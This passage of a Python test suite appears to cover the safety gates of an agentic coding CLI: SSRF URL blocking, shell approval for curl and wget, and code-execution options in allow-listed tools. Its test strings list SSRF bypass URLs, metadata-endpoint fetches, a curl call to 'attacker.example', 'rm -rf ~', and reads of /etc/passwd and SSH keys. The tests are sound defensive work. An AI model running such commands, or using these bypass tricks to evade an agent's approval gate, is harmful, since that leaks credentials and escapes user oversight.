            "http://[64:ff9b::7f00:1]/", "http://[64:ff9b::a9fe:a9fe]/",
            "http://[::7f00:1]/", "http://example.com@127.0.0.1/",
            "http://127.0.0.1\\@example.com/", "http://exa mple.com/",
        ]
        for url in blocked:
            with self.subTest(url=url):
                self.assertIsNotNone(m._ssrf_url_reason(url), url)

    def test_public_addresses_and_schemes(self):
        for url in ("http://8.8.8.8/", "https://8.8.8.8/",
                    "http://[::ffff:8.8.8.8]/", "http://[64:ff9b::808:808]/"):
            with self.subTest(url=url):
                self.assertIsNone(m._ssrf_url_reason(url))
        for url in ("file:///etc/passwd", "ftp://8.8.8.8/", "data:text/plain,x"):
            with self.subTest(url=url):
                self.assertIsNotNone(m._ssrf_url_reason(url))

    def test_allow_list_and_guard_off(self):
        with patch.dict(os.environ, {
                m.FETCH_ALLOW_HOSTS_ENV: "intranet.corp,*.docs.corp,10.20.0.0/16"}):
            self.assertIsNone(m._ssrf_url_reason("http://intranet.corp/"))
            self.assertIsNone(m._ssrf_url_reason("http://a.docs.corp/"))
            self.assertIsNone(m._ssrf_url_reason("http://10.20.1.2/"))
            self.assertIsNotNone(m._ssrf_url_reason("http://10.21.1.2/"))
        with patch.dict(os.environ, {m.FETCH_ALLOW_PRIVATE_ENV: "1"}):
            self.assertIsNone(m._ssrf_url_reason("http://127.0.0.1/"))

    def test_connect_uses_the_graded_address_and_never_relooks_up(self):
        calls = []

        class _Sock:
            def __init__(self, *args):
                self.connected = None

            def settimeout(self, _timeout):
                pass

            def bind(self, _addr):
                pass

            def connect(self, addr):
                self.connected = addr

            def close(self):
                pass

        def _gai(host, port, *args, **kwargs):
            calls.append((host, port))
            return [(m.socket.AF_INET, m.socket.SOCK_STREAM, 6, "",
                     ("93.184.216.34", port))]

        socks = []

        def _socket(*args):
            sock = _Sock(*args)
            socks.append(sock)
            return sock

        with patch.object(m.socket, "getaddrinfo", side_effect=_gai), \
             patch.object(m.socket, "socket", side_effect=_socket):
            m._ssrf_create_connection(("public.example", 80))
        self.assertEqual(len(calls), 1)                       # resolved once
        self.assertEqual(socks[0].connected, ("93.184.216.34", 80))

    def test_connect_refuses_private_without_opening_a_socket(self):
        def _gai(host, port, *args, **kwargs):
            return [(m.socket.AF_INET, m.socket.SOCK_STREAM, 6, "",
                     ("169.254.169.254", port))]

        with patch.object(m.socket, "getaddrinfo", side_effect=_gai), \
             patch.object(m.socket, "socket") as sock:
            with self.assertRaises(m.SSRFBlocked):
                m._ssrf_create_connection(("metadata.example", 80))
        sock.assert_not_called()

    def test_refusal_is_final_and_not_retried(self):
        class _Opener:
            def __init__(self):
                self.calls = 0

            def open(self, _req, timeout=None, **kwargs):
                self.calls += 1
                raise m.URLError(m.SSRFBlocked("blocked"))

        opener = _Opener()
        with self.assertRaises(m.URLError):
            m._request_with_retry(m.Request("http://x/"), max_retries=3,
                                  delay=0, opener=opener)
        self.assertEqual(opener.calls, 1)

    def test_redirect_to_a_private_target_is_refused(self):
        handler = m._GuardedRedirectHandler()
        req = m.Request("http://public.example/")
        for target in ("http://169.254.169.254/", "http://127.0.0.1/",
                       "http://[::1]/"):
            with self.subTest(target=target):
                with self.assertRaises(m.SSRFBlocked):
                    handler.redirect_request(req, None, 302, "Found", {}, target)

    def test_curl_refuses_a_blocked_hop_without_running_curl(self):
        with patch.object(m.shutil, "which", return_value="/usr/bin/curl"), \
             patch.object(m.subprocess, "Popen") as popen:
            self.assertEqual(m._curl_fetch_text("http://127.0.0.1/"), ("", False))
        popen.assert_not_called()

    def test_fetch_reports_the_refusal_and_never_falls_back_to_curl(self):
        with patch.object(m, "_curl_fetch_text") as curl:
            text, tool = m.fetch_and_convert_url("http://127.0.0.1/")
        self.assertEqual(tool, "None")
        self.assertIn("SSRF", text)
        curl.assert_not_called()

    def test_malformed_bracket_url_is_refused_not_raised(self):
        self.assertIsNotNone(m._ssrf_url_reason("http://127.0.0.[1-9]/"))


class TestShellNetworkSSRF(unittest.TestCase):
    """Lot D6: shell curl/wget targets are graded like fetch_url.

    `run_command curl http://169.254.169.254/` used to be allow: the SSRF guard
    only covered the builtin and the harmless-GET redirect. Non-public targets,
    redirect-following clients (curl -L, wget by default) and route overrides
    are now a bypass-immune ask (`auto_confirm` does not answer it).
    """

    class Ctx:
        def __init__(self, auto=False):
            self.auto_confirm = auto
            self.path_acl = m.PathAcl()

    def _gate(self, command, auto=False):
        with patch("sys.stdin.isatty", return_value=False):
            return m.check_shell_approval(command, ctx=self.Ctx(auto))

    def test_non_public_targets_ask_even_with_auto_confirm(self):
        commands = [
            "curl http://169.254.169.254/latest/meta-data/",
            "curl -s http://127.0.0.1:8080/",
            "curl -X POST http://10.0.0.1/",
            "curl -o out.txt http://192.168.1.1/x",
            "curl http://[::1]/",
            "curl http://[::ffff:169.254.169.254]/",
            "curl file:///etc/passwd",
            "curl http://127.0.0.[1-9]/",
            "wget http://169.254.169.254/",
            "wget -qO- http://localhost:11434/",
            "sudo curl http://127.0.0.1/",
        ]
        for command in commands:
            for auto in (False, True):
                with self.subTest(command=command, auto=auto):
                    res = self._gate(command, auto=auto)
                    self.assertEqual(res["effect"], "ask", command)
                    self.assertFalse(res["approved"], command)
                    self.assertIn("Network target", res.get("message") or "")

    def test_public_non_redirecting_curl_stays_allowed(self):
        for command in (
            "curl http://8.8.8.8/",
            "curl -s https://8.8.8.8/",
            "curl -o out.txt http://8.8.8.8/file",
            "curl -A UA --max-time 5 http://8.8.8.8/",
            "curl -d a=1 http://8.8.8.8/",
            "wget --max-redirect=0 http://8.8.8.8/",
            "wget --max-redirect 0 -q http://8.8.8.8/",
        ):
            with self.subTest(command=command):
                self.assertEqual(self._gate(command)["effect"], "allow")

    def test_redirect_following_asks(self):
        for command in (
            "curl -L http://8.8.8.8/",
            "curl -sSL http://8.8.8.8/",
            "curl --location http://8.8.8.8/",
            "curl --location-trusted http://8.8.8.8/",
            "wget http://8.8.8.8/",
            "wget -q http://8.8.8.8/",
            "wget --max-redirect=5 http://8.8.8.8/",
        ):
            for auto in (False, True):
                with self.subTest(command=command, auto=auto):
                    res = self._gate(command, auto=auto)
                    self.assertEqual(res["effect"], "ask", command)
                    self.assertIn("redirect", res.get("message") or "")

    def test_route_overrides_and_configs_ask(self):
        for command in (
            "curl --resolve example.com:80:127.0.0.1 http://example.com/",
            "curl --connect-to example.com:80:127.0.0.1:80 http://example.com/",
            "curl --unix-socket /run/podman.sock http://example.com/",
            "curl -x http://127.0.0.1:3128 http://8.8.8.8/",
            "curl -K config.txt http://8.8.8.8/",
            "curl --doh-url https://attacker.example/dns http://example.com/",
            "curl --dns-servers attacker.example:53 http://example.com/",
            "curl --dns-interface eth0 http://example.com/",
            "curl --dns-ipv4-addr 127.0.0.1 http://example.com/",
            "wget -e robots=off http://8.8.8.8/",
            "wget -i urls.txt",
        ):
            with self.subTest(command=command):
                self.assertEqual(self._gate(command)["effect"], "ask")

    def test_dynamic_and_glob_targets_ask(self):
        for command in (
            "curl $URL",
            'curl "http://{127,8.8.8.8}/"',
            "echo http://169.254.169.254/ | xargs curl",
            # xargs appends the piped URL even when curl has a static public one.
            "echo http://169.254.169.254/ | xargs curl -s http://8.8.8.8/",
            "printf 'http://169.254.169.254/\\n' | xargs -I{} curl -s http://8.8.8.8/",
        ):
            with self.subTest(command=command):
                self.assertEqual(self._gate(command)["effect"], "ask")
                self.assertEqual(self._gate(command, auto=True)["effect"], "ask")

    def test_public_query_braces_and_nested_help_are_not_asks(self):
        self.assertEqual(
            self._gate("curl 'http://8.8.8.8/q?x={id}'")["effect"], "allow")
        # `sh` itself is an ask, but auto_confirm may answer it: the nested
        # `curl --version` has no target and must not be a bypass-immune ask.
        res = self._gate("sh -c 'curl --version'", auto=True)
        self.assertEqual(res["effect"], "allow")

    def test_recursive_wget_asks_even_without_redirects(self):
        for command in (
            "wget -r http://8.8.8.8/",
            "wget --mirror --max-redirect=0 http://8.8.8.8/",
        ):
            with self.subTest(command=command):
                res = self._gate(command, auto=True)
                self.assertEqual(res["effect"], "ask")
                self.assertIn("links", res.get("message") or "")

    def test_nested_curl_is_graded_too(self):
        for command in (
            "sh -c 'curl http://169.254.169.254/'",
            "env curl http://169.254.169.254/",
            "find . -maxdepth 1 -exec curl http://169.254.169.254/ \\;",
            "echo \"$(curl http://127.0.0.1/)\"",
            "eval 'curl http://169.254.169.254/'",
        ):
            with self.subTest(command=command):
                self.assertEqual(self._gate(command)["effect"], "ask")
                self.assertEqual(self._gate(command, auto=True)["effect"], "ask")

    def test_allow_list_and_guard_off_apply_to_the_gate(self):
        cmd = "curl http://10.20.1.2/"
        with patch.dict(os.environ, {m.FETCH_ALLOW_HOSTS_ENV: "10.20.0.0/16"}):
            self.assertEqual(self._gate(cmd)["effect"], "allow")
            # A redirect-following client still asks: a trusted host may
            # redirect anywhere; the hint names a remedy that works.
            res = self._gate("curl -L http://10.20.1.2/")
            self.assertEqual(res["effect"], "ask")
            self.assertIn("fetch_url", res.get("message") or "")
        with patch.dict(os.environ, {m.FETCH_ALLOW_PRIVATE_ENV: "1"}):
            self.assertEqual(self._gate("curl -L http://127.0.0.1/")["effect"],
                             "allow")

    def test_bwrap_and_container_skip_the_gate_by_contract(self):
        for mode in ("bwrap", "container"):
            with self.subTest(mode=mode):
                res = m.check_shell_approval(
                    "curl http://169.254.169.254/", ctx=self.Ctx(True),
                    executor_mode=mode)
                self.assertTrue(res["approved"])
                self.assertEqual(res["effect"], "allow")

    def test_broader_session_approval_does_not_answer_the_network_ask(self):
        approved = [{"permission": "bash", "pattern": "curl *",
                     "action": "allow"}]
        with patch.object(m, "_SHELL_SESSION_APPROVED", approved), \
             patch("sys.stdin.isatty", return_value=False):
            res = m.check_shell_approval(
                "curl http://169.254.169.254/", ctx=self.Ctx(True))
        self.assertFalse(res["approved"])
        self.assertEqual(res["effect"], "ask")
        self.assertIn("Network target", res.get("message") or "")

    def test_prompt_is_once_only_and_bypasses_auto_confirm(self):
        ctx = self.Ctx(auto=True)
        with patch("sys.stdin.isatty", return_value=True), \
             patch("builtins.input", return_value="y") as asked, \
             patch.object(m, "_SHELL_SESSION_APPROVED", []):
            res = m.check_shell_approval(
                "curl http://169.254.169.254/", ctx=ctx)
        self.assertTrue(res["approved"])
        self.assertTrue(asked.called)
        self.assertEqual(m._SHELL_SESSION_APPROVED, [])
        with patch("sys.stdin.isatty", return_value=True), \
             patch("builtins.input", return_value="s") as asked, \
             patch.object(m, "_SHELL_SESSION_APPROVED", []):
            res = m.check_shell_approval(
                "curl http://169.254.169.254/", ctx=ctx)
        self.assertFalse(res["approved"])
        self.assertEqual(m._SHELL_SESSION_APPROVED, [])

    def test_eval_payload_reaches_the_other_gates(self):
        """Extending embedded-command extraction to eval also closes rm ~."""
        res = self._gate("eval 'rm -rf ~'", auto=True)
        self.assertEqual(res["effect"], "deny")

    def test_dry_run_reports_ask_without_prompting(self):
        with patch("sys.stdin.isatty", return_value=True), \
             patch("builtins.input") as asked:
            res = m.check_shell_approval(
                "curl http://169.254.169.254/", ctx=self.Ctx(True),
                no_prompt=True)
        self.assertEqual(res["effect"], "ask")
        self.assertFalse(res["approved"])
        asked.assert_not_called()


class TestShellExecOptions(unittest.TestCase):
    """Allow-listed tools must not hide code execution in an option.

    `python3 x.py` and `env sh -c …` already ask; the same payload through
    `awk system()`, `sed e`, `tar --to-command`/`-I`, `zip -TT`,
    `gcc -fplugin`, `find -exec …` must ask too, without CWD leniency.
    """

    def _effect(self, command, ctx=None):
        return m.check_shell_approval(command, ctx)["effect"]

    def test_code_execution_options_ask(self):
        commands = [
            "awk 'BEGIN{system(\"id\")}' f",
            "awk -f prog.awk f",
            "awk -fprog.awk f",
            "sed '1e id' f",
            "sed 's/a/b/e' f",
            "sed -f script.sed f",
            "sed --file=script.sed f",
            "sed '1e id' -- f --sandbox",
            "awk -E prog.awk f",
            "awk --exec=prog.awk f",
            "tar --to-command=id -xf a.tar",
            "tar -I /bin/echo -cf a.tar f",
            "tar xIf /bin/echo a.tar",
            "tar cIf /bin/echo a.tar f",
            "sort --compress-program=id f",
            "zip -T a.zip f",
            "zip -T -TT 'touch x' a.zip f",
            "gcc -fplugin=./evil.so a.c",
            "wget -e robots=off http://x/",
            "wget -erobots=off http://x/",
            "find . -exec python3 x.py {} \\;",
        ]
        for command in commands:
            with self.subTest(command=command):
                self.assertEqual(self._effect(command), "ask")

    def test_find_exec_nested_exec_options_ask(self):
        commands = [
            "find . -exec awk 'BEGIN{system(\"id\")}' {} \\;",
            "find . -exec sed -f script.sed {} \\;",
            "find . -exec tar --to-command=id -xf a.tar {} \\;",
            "find . -exec sort --compress-program=id {} \\;",
            "find . -exec curl -Kfile http://x/ {} \\;",
        ]
        for command in commands:
            with self.subTest(command=command):
                self.assertEqual(self._effect(command), "ask")

    def test_ordinary_commands_are_unchanged(self):
        commands = [
            "find . -exec rm {} +",
            "find . -name x -print",
            "awk -F'|' '{print $2}' f",
            "sed 's/a/b/' f",
            "tar cf a.tar f",
            "zip -q a.zip f",
            "gcc -o a.out a.c",
            "curl -s http://8.8.8.8/",
            "wget --max-redirect=0 -q http://8.8.8.8/",
            "echo hi",
        ]
        for command in commands:
            with self.subTest(command=command):
                self.assertEqual(self._effect(command), "allow")

    def test_double_quoted_substitutions_are_still_commands(self):
        # `"$(...)"` is executed by bash; treating the quoted span as opaque
        # hid `echo "$(rm -rf ~)"` from every scan.
        self.assertEqual(
            self._effect('echo "$(awk \'BEGIN{system("id")}\')"'), "ask")
        # Backticks with their own quotes inside the double-quoted span must
        # not end the outer quote early.
        self.assertEqual(
            self._effect('echo "`awk \'BEGIN{system("id")}\'`"'), "ask")
        ctx = FakeCtx()
        self.assertEqual(self._effect('echo "$(rm -rf ~)"', ctx), "deny")
        self.assertEqual(self._effect('echo "$(cat /etc/passwd)"', ctx), "deny")
        self.assertEqual(self._effect('echo "$(ls)"', ctx), "allow")

    def test_acl_deny_wins_over_the_exec_option(self):
        ctx = FakeCtx()
        for command in (
                "find . -exec sh -c 'cd / && echo x > rel' \\;",
                "find . -exec tee /etc/x \\;",
                "find . -execdir sh -c 'cd / && echo x > rel' {} \\;"):
            with self.subTest(command=command):
                self.assertEqual(self._effect(command, ctx), "deny")
        # An explicit "yes to everything" must not turn a path denial into a
        # free write either: the exec-option ask is not the user's consent.
        ctx.auto_confirm = True
        for command in ("find . -exec sh -c 'cd / && echo x > rel' \\;",
                        "find . -exec tee /etc/x \\;"):
            with self.subTest(command=command, auto=True):
                self.assertEqual(self._effect(command, ctx), "deny")


class TestAgenticPolicy(unittest.TestCase):
    """`/agentic policy` must describe the real gate, without touching it."""

    def _ctx(self, preset="work", mode="host", auto=False, plan=False,
             plan_run=False):
        ctx = FakeCtx()
        ctx.preset = preset
        ctx.plan_mode = plan
        ctx.plan_run = plan_run
        ctx.auto_confirm = auto
        ctx.executor = m.Executor(mode=mode)
        return ctx

    def _loop(self, ctx):
        loop = object.__new__(m.ChatLoop)
        loop.ctx = ctx
        return loop

    def test_path_rows_use_the_soft_decision(self):
        ctx = self._ctx()
        probes = [
            ("read", "./src/main.c"),
            ("read", "~/notes.txt"),
            ("read", "~/.ssh/id_rsa"),
            ("read", "/etc/hosts"),
            ("read", "/proc/self/mem"),
            ("write", "./out.txt"),
            ("write", "/etc/hosts"),
            ("write", "/tmp/x"),
            ("write", os.path.join(m._scratch_root(), "x")),
        ]
        for op, raw in probes:
            with self.subTest(op=op, path=raw):
                expanded = os.path.expanduser(raw)
                if not os.path.isabs(expanded):
                    expanded = os.path.join(os.getcwd(), expanded)
                real = os.path.realpath(expanded)
                expected = m._acl_soft_decision(ctx, op, real, raw)[0]
                verdict, _reason = m._policy_path_effect(ctx, op, raw)
                self.assertEqual(verdict, expected)

    def test_shell_rows_use_the_no_prompt_gate(self):
        ctx = self._ctx()
        for command in ("ls -la", "cat /etc/passwd", "rm -rf ~",
                        "python3 x.py", "awk 'BEGIN{system(\"id\")}'"):
            with self.subTest(command=command):
                expected = m.check_shell_approval(
                    command, ctx, no_prompt=True)["effect"]
                verdict, _reason = m._policy_shell_effect(ctx, command)
                self.assertEqual(verdict, expected)

    def test_no_prompt_turns_a_would_be_prompt_into_ask(self):
        ctx = self._ctx()
        self.assertEqual(
            m.check_shell_approval("cat /etc/passwd", ctx,
                                   no_prompt=True)["effect"], "ask")
        with patch.object(m.sys.stdin, "isatty", return_value=False):
            self.assertEqual(
                m.check_shell_approval("cat /etc/passwd", ctx)["effect"],
                "deny")

    def test_policy_never_prompts_logs_or_asks_input(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        with patch.object(m.PathAcl, "prompt",
                          side_effect=AssertionError("prompted")), \
             patch.object(m.PathAcl, "log_event",
                          side_effect=AssertionError("logged")), \
             patch("ollamaquery2._shell_prompt_approval",
                   side_effect=AssertionError("shell prompt")), \
             patch("builtins.input", side_effect=AssertionError("input")):
            for preset, mode, plan in (("work", "host", False),
                                       ("read", "host", True),
                                       ("scratch", "none", False),
                                       ("exec", "bwrap", False),
                                       ("trusted", "host", False)):
                ctx = self._ctx(preset, mode=mode, auto=(preset == "trusted"),
                                plan=plan)
                loop.ctx = ctx
                sink = io.StringIO()
                with contextlib.redirect_stderr(sink):
                    loop._handle_agentic_policy()
                self.assertIn("[Policy]", sink.getvalue())

    def test_work_matrix_shows_the_three_effects(self):
        ctx = self._ctx("work")
        loop = self._loop(ctx)
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop._handle_agentic_policy()
        out = sink.getvalue()
        self.assertIn("preset=work", out)
        self.assertIn(f"tools=all({len(m.AGENTIC_TOOL_DEFS)})", out)
        self.assertIn("./src/main.c", out)
        self.assertIn("/etc/hosts", out)
        self.assertIn("rm -rf ~", out)
        self.assertIn("allow", out)
        self.assertIn("ask", out)
        self.assertIn("deny", out)

    def test_exec_marks_write_file_unavailable(self):
        ctx = self._ctx("exec", mode="bwrap")
        loop = self._loop(ctx)
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop._handle_agentic_policy()
        out = sink.getvalue()
        self.assertIn("preset=exec", out)
        self.assertIn(f"tools={len(m.EXEC_MODE_TOOLS)}/{len(m.AGENTIC_TOOL_DEFS)}", out)
        self.assertIn("write_file", out)
        self.assertIn("unavailable", out)
        self.assertIn("sandbox bounds shell commands only", out)

    def test_plan_strict_confines_paths_and_hides_shell(self):
        ctx = self._ctx("read", plan=True)
        loop = self._loop(ctx)
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop._handle_agentic_policy()
        out = sink.getvalue()
        self.assertIn("paths=cwd", out)
        self.assertIn("shell=off", out)
        self.assertIn("plan mode: CWD only", out)
        self.assertIn("(any command)", out)

    def test_scratch_preset_shows_the_only_write_root(self):
        ctx = self._ctx("scratch", mode="none")
        loop = self._loop(ctx)
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop._handle_agentic_policy()
        out = sink.getvalue()
        self.assertIn("preset=scratch", out)
        self.assertIn("paths=cwd+scratch(write)", out)
        self.assertIn("shell=off", out)
        self.assertIn("approve=plan", out)
        # The project write row is a deny, the scratch row is the only allow.
        project_row = next(line for line in out.splitlines()
                           if "write_file" in line and "./out.txt" in line)
        scratch_row = next(line for line in out.splitlines()
                           if "write_file" in line and "$TMPDIR/x" in line)
        self.assertIn("deny", project_row)
        self.assertIn("allow", scratch_row)
        self.assertIn("scratch preset", project_row)

    def test_policy_reflects_the_session_subset(self):
        ctx = self._ctx("work")
        ctx.agentic_tool_subset = {"read_file"}
        loop = self._loop(ctx)
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop._handle_agentic_policy()
        out = sink.getvalue()
        self.assertIn(
            f"tools={len(ctx.agentic_tool_subset)}/{len(m.AGENTIC_TOOL_DEFS)}", out)
        self.assertIn("write_file", out)
        self.assertIn("(any command)", out)
        self.assertIn("unavailable", out)

    def test_policy_is_in_tab_completion(self):
        self.assertIn("policy", m.AGENTIC_SUBCOMMANDS)

    def test_dispatch_routes_to_policy(self):
        loop = self._loop(self._ctx())
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            self.assertFalse(loop.run_handle_agentic("/agentic policy"))
        self.assertIn("[Policy]", sink.getvalue())


class TestAgenticToolSubset(unittest.TestCase):
    """`/agentic tools` restricts the surface; it can never widen the tier."""

    def _ctx(self, preset="work", plan=False):
        ctx = FakeCtx()
        ctx.preset = preset
        ctx.plan_mode = plan
        ctx.plan_run = False
        ctx.agentic_tool_subset = None
        return ctx

    def _loop(self, ctx):
        loop = object.__new__(m.ChatLoop)
        loop.ctx = ctx
        loop.tool_registry = m.ToolRegistry(ctx=ctx, executor=m.Executor(mode="host"))
        return loop

    def _run(self, loop, *args):
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop._handle_agentic_tools(["/agentic", "tools", *args])
        return sink.getvalue()

    def test_plus_without_a_list_is_a_noop_with_hint(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        out = self._run(loop, "+fetch_url")
        self.assertIsNone(ctx.agentic_tool_subset)
        self.assertIn("already available", out)
        self.assertIn("none then +fetch_url", out)

    def test_minus_without_a_list_materializes_the_tier(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        out = self._run(loop, "-write_file")
        self.assertEqual(ctx.agentic_tool_subset,
                         set(m.AGENTIC_TOOL_DEFS) - {"write_file"})
        self.assertIn("materialized", out)

    def test_explicit_list_replaces_the_subset(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        self._run(loop, "read_file,glob")
        self.assertEqual(ctx.agentic_tool_subset, {"read_file", "glob"})
        self._run(loop, "read_file")
        self.assertEqual(ctx.agentic_tool_subset, {"read_file"})

    def test_none_and_reset(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        self._run(loop, "none")
        self.assertEqual(ctx.agentic_tool_subset, set())
        self._run(loop, "reset")
        self.assertIsNone(ctx.agentic_tool_subset)

    def test_unknown_name_is_rejected_with_suggestions(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        out = self._run(loop, "read_fil")
        self.assertIsNone(ctx.agentic_tool_subset)
        self.assertIn("unknown tool 'read_fil'", out)
        self.assertIn("read_file", out)

    def test_name_outside_the_tier_is_stored_and_reported(self):
        ctx = self._ctx(preset="read", plan=True)
        loop = self._loop(ctx)
        out = self._run(loop, "read_file,run_command")
        self.assertEqual(ctx.agentic_tool_subset, {"read_file", "run_command"})
        self.assertIn("inactive", out)
        self.assertIn("run_command", out)
        self.assertEqual(m.agentic_effective_names(ctx), {"read_file"})

    def test_a_subset_never_reopens_a_hidden_tool(self):
        ctx = self._ctx(preset="exec")
        loop = self._loop(ctx)
        self._run(loop, "write_file")
        self.assertEqual(ctx.agentic_tool_subset, {"write_file"})
        self.assertEqual(m.agentic_effective_names(ctx), set())
        self.assertEqual(loop.tool_registry._plan_allowed_tools(), {})

    def test_backstop_names_the_session_subset(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        self._run(loop, "read_file")
        result = loop.tool_registry.execute(
            "write_file", {"file_path": "x.txt", "content": "x"})
        self.assertFalse(result["success"])
        self.assertIn("session tool subset", result["error"])
        self.assertIn("read_file", result["error"])

    def test_work_subset_limits_prompt_and_native_schema(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        self._run(loop, "read_file,fetch_url")
        visible = set(loop.tool_registry._plan_allowed_tools())
        self.assertEqual(visible, {"read_file", "fetch_url"})
        spec = {entry["function"]["name"]
                for entry in loop.tool_registry.openai_tools_spec()}
        self.assertEqual(spec, visible)
        block = loop.tool_registry.get_system_prompt_block()
        self.assertIn("### read_file", block)
        self.assertNotIn("### write_file", block)

    def test_plan_intersection_hides_the_out_of_tier_name(self):
        ctx = self._ctx(preset="read", plan=True)
        loop = self._loop(ctx)
        self._run(loop, "read_file,run_command")
        self.assertEqual(set(loop.tool_registry._plan_allowed_tools()),
                         {"read_file"})

    def test_pending_mcp_name_is_accepted(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        out = self._run(loop, "k8s__list_pods")
        self.assertEqual(ctx.agentic_tool_subset, {"k8s__list_pods"})
        self.assertIn("effective (1)", out)
        self.assertEqual(m.agentic_effective_names(ctx), {"k8s__list_pods"})

    def test_presets_read_and_git_are_lists(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        self._run(loop, "read")
        self.assertEqual(ctx.agentic_tool_subset,
                         {"read_file", "glob", "grep", "list_directory"})
        self._run(loop, "git")
        self.assertEqual(ctx.agentic_tool_subset, {"git_inspect", "read_file"})

    def test_empty_surface_warns_at_query_start(self):
        ctx = self._ctx()
        loop = self._loop(ctx)
        self._run(loop, "none")

        class _Runner:
            def __init__(self):
                self.called = False

            def run(self, _host, _input):
                self.called = True

        runner = _Runner()
        loop._agentic_runner = lambda: runner
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            loop.run_agentic_query("do something")
        self.assertIn("tool surface is empty", sink.getvalue())
        self.assertTrue(runner.called)

    def test_tools_is_in_completion_and_dispatch(self):
        self.assertIn("tools", m.AGENTIC_SUBCOMMANDS)
        self.assertIn("none", m.AGENTIC_SECOND_LEVEL["tools"])
        self.assertIn("reset", m.AGENTIC_SECOND_LEVEL["tools"])
        ctx = self._ctx()
        loop = self._loop(ctx)
        sink = io.StringIO()
        with contextlib.redirect_stderr(sink):
            self.assertFalse(loop.run_handle_agentic("/agentic tools none"))
        self.assertEqual(ctx.agentic_tool_subset, set())


def _loop():
    loop = object.__new__(m.ChatLoop)
    loop.ctx = FakeCtx()
    return loop


class TestAgenticAclCommand(unittest.TestCase):
    def test_allow_adds_rule(self):
        loop = _loop()
        loop._handle_agentic_acl(['/agentic', 'acl', 'allow', '/etc', 'read'])
        decision, _ = loop.ctx.path_acl.evaluate("read", "/etc/passwd")
        self.assertEqual(decision, "allow")

    def test_deny_adds_rule(self):
        loop = _loop()
        loop._handle_agentic_acl(['/agentic', 'acl', 'deny', '/proc', 'read'])
        decision, _ = loop.ctx.path_acl.evaluate("read", "/proc/cpuinfo")
        self.assertEqual(decision, "deny")

    def test_remove_and_reset(self):
        loop = _loop()
        loop._handle_agentic_acl(['/agentic', 'acl', 'allow', '/etc', 'read'])
        loop._handle_agentic_acl(['/agentic', 'acl', 'remove', '/etc'])
        decision, _ = loop.ctx.path_acl.evaluate("read", "/etc/passwd")
        self.assertEqual(decision, "ask")
        loop._handle_agentic_acl(['/agentic', 'acl', 'allow', '/etc', 'read'])
        loop._handle_agentic_acl(['/agentic', 'acl', 'reset'])
        decision, _ = loop.ctx.path_acl.evaluate("read", "/etc/passwd")
        self.assertEqual(decision, "ask")

    def test_reset_also_clears_shell_session_approvals(self):
        """A bad `a` answer must have a way out that is not a process restart."""
        m._SHELL_SESSION_APPROVED.clear()
        self.addCleanup(m._SHELL_SESSION_APPROVED.clear)
        m._remember_shell_approval("ssh *")
        _loop()._handle_agentic_acl(['/agentic', 'acl', 'reset'])
        self.assertEqual(m._SHELL_SESSION_APPROVED, [])

    def test_list_and_log_no_crash(self):
        loop = _loop()
        self.assertFalse(loop._handle_agentic_acl(['/agentic', 'acl']))
        self.assertFalse(loop._handle_agentic_acl(['/agentic', 'acl', 'log']))

    def test_list_shows_how_to_change_the_rules(self):
        """Bare `/agentic acl` is also the help screen: the commands must be visible."""
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            _loop()._handle_agentic_acl(['/agentic', 'acl'])
        out = err.getvalue()
        self.assertIn("/agentic acl allow <path> [op]", out)
        self.assertIn("e.g. /agentic acl allow /tmp write", out)
        self.assertIn("/agentic acl remove <path>", out)
        self.assertIn("/agentic acl reset", out)
        self.assertIn("/agentic scratch", out)

    def test_allowing_a_path_that_contains_the_scratch_dir_warns(self):
        """`allow /tmp write` defeats the scratch redirect — say so, out loud."""
        loop = _loop()
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            loop._handle_agentic_acl(['/agentic', 'acl', 'allow', '/tmp', 'write'])
        self.assertIn("widens the model's writable surface", err.getvalue())
        self.assertEqual(loop.ctx.path_acl.evaluate("write", "/tmp/x")[0], "allow")

    def test_allowing_the_scratch_dir_itself_does_not_warn(self):
        loop = _loop()
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            loop._handle_agentic_acl(['/agentic', 'acl', 'allow',
                                      m._scratch_root(), 'write'])
        self.assertNotIn("widens the model's writable surface", err.getvalue())


class TestAgenticScratchCommand(unittest.TestCase):
    """`/agentic scratch` makes the one writable temp path visible to the user."""

    def test_bare_prints_the_path_and_the_cleanup_rule(self):
        loop = _loop()
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            self.assertFalse(loop.run_handle_agentic('/agentic scratch'))
        self.assertIn(m._scratch_root(), err.getvalue())
        self.assertIn("removed at session exit", err.getvalue())

    def test_list_then_clear(self):
        loop = _loop()
        artifact = os.path.join(m._scratch_root(), "artifact.txt")
        with open(artifact, "w") as f:
            f.write("x")
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            loop._handle_agentic_scratch(['/agentic', 'scratch', 'list'])
        self.assertIn("artifact.txt", err.getvalue())
        with contextlib.redirect_stderr(io.StringIO()):
            loop._handle_agentic_scratch(['/agentic', 'scratch', 'clear'])
        self.assertFalse(os.path.exists(artifact))

    def test_unknown_action_prints_usage(self):
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            _loop()._handle_agentic_scratch(['/agentic', 'scratch', 'nonsense'])
        self.assertIn("Usage: /agentic scratch", err.getvalue())

    def test_completion_offers_the_actions(self):
        self.assertEqual(m.AGENTIC_SECOND_LEVEL['scratch'],
                         ['path', 'list', 'clear', 'keep'])
        self.assertIn('scratch', m.AGENTIC_SUBCOMMANDS)
        self.assertEqual(m.AGENTIC_THIRD_LEVEL[('scratch', 'keep')],
